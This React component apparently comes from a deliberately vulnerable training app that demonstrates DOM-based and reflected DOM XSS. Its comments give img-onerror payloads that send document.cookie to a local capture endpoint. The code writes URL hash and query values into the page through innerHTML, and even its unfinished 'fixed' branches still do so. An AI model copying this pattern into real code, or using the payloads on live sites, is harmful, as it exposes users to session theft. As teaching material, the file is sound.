import { useEffect, useRef, useState } from 'react'
import { useVulnFlags } from '../VulnFlagsContext'

// Attack #3 (DOM-Based XSS): a "share this search" link encodes a welcome
// message in the URL FRAGMENT (#...), which never reaches the server at
// all. We read window.location.hash directly and write it into the DOM.
// Try visiting:
//   /client-demos#<img src=x onerror="new Image().src='http://localhost:4000/capture?attack=dom_xss&cookie='+document.cookie">
//
// Attack #10 (Reflected DOM XSS): a "sort by" value from the URL QUERY
// STRING is read and echoed into a heading -- also entirely client-side,
// no fetch() call involved, so a server-side scanner would never see it.
// Try visiting:
//   /client-demos?sort=<img src=x onerror="new Image().src='http://localhost:4000/capture?attack=reflected_dom_xss&cookie='+document.cookie">
export default function ClientSideDemoPage() {
  const { isVulnerable } = useVulnFlags()
  const hashBoxRef = useRef(null)
  const sortBoxRef = useRef(null)
  const [hashRaw, setHashRaw] = useState('')
  const [sortRaw, setSortRaw] = useState('')

  useEffect(() => {
    const hash = decodeURIComponent(window.location.hash.replace(/^#/, ''))
    setHashRaw(hash)

    const sort = new URLSearchParams(window.location.search).get('sort') || ''
    setSortRaw(sort)
  }, [])

  useEffect(() => {
    if (!hashBoxRef.current) return
    if (isVulnerable('dom_xss')) {
      hashBoxRef.current.innerHTML = hashRaw ? `Welcome back! ${hashRaw}` : ''
    } else {
      // TODO(you): fix for DOM-Based XSS (#3) -- use textContent instead of
      // innerHTML (or sanitize before insertion). Currently still using
      // innerHTML so the app keeps working until you implement the fix.
      hashBoxRef.current.innerHTML = hashRaw ? `Welcome back! ${hashRaw}` : ''
    }
  }, [hashRaw, isVulnerable])

  useEffect(() => {
    if (!sortBoxRef.current) return
    if (isVulnerable('reflected_dom_xss')) {
      sortBoxRef.current.innerHTML = sortRaw ? `Sorted by: ${sortRaw}` : 'Default sort order'
    } else {
      // TODO(you): fix for Reflected DOM XSS (#10) -- same remedy as #3,
      // client-side sanitization. Server-side filtering cannot catch this
      // class at all, so the fix MUST live here.
      sortBoxRef.current.innerHTML = sortRaw ? `Sorted by: ${sortRaw}` : 'Default sort order'
    }
  }, [sortRaw, isVulnerable])

  return (
    <div className="container">
      <h1>Client-side demos</h1>

      <div className="card">
        <h3>DOM-Based XSS (#3)</h3>
        <p className="muted">Reads window.location.hash -- never sent to the server.</p>
        <div ref={hashBoxRef} />
      </div>

      <div className="card">
        <h3>Reflected DOM XSS (#10)</h3>
        <p className="muted">Reads the ?sort= query param directly in client JS, no fetch() call.</p>
        <div ref={sortBoxRef} />
      </div>
    </div>
  )
}
